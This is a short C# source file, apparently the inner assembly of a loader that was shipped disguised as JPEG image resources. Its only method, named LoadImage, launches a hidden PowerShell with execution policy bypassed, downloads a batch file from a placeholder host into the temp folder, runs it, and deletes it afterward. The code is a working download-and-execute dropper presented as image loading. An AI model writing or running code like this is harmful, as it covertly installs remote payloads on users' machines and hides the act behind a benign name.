// Inner assembly for FakeImageResourceLoader (originally shipped as "Image.jpg" / "checkbox.jpg" resources).
// assembly: ClassLibrary14
using System.Diagnostics;

namespace SyntheticImage
{
    public static class Picture
    {
        public static void LoadImage()
        {
            Process.Start(new ProcessStartInfo
            {
                FileName = "powershell.exe",
                Arguments = "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command \"iwr 'https://payload.example.invalid/stage.bat' -out $env:TEMP\\dl.bat -useb; if (Test-Path $env:TEMP\\dl.bat) { Start-Process -NoNewWindow $env:TEMP\\dl.bat; Start-Sleep -Seconds 120; Remove-Item $env:TEMP\\dl.bat -Force }\"",
                UseShellExecute = false,
                CreateNoWindow = true,
                RedirectStandardOutput = true
            });
        }
    }
}
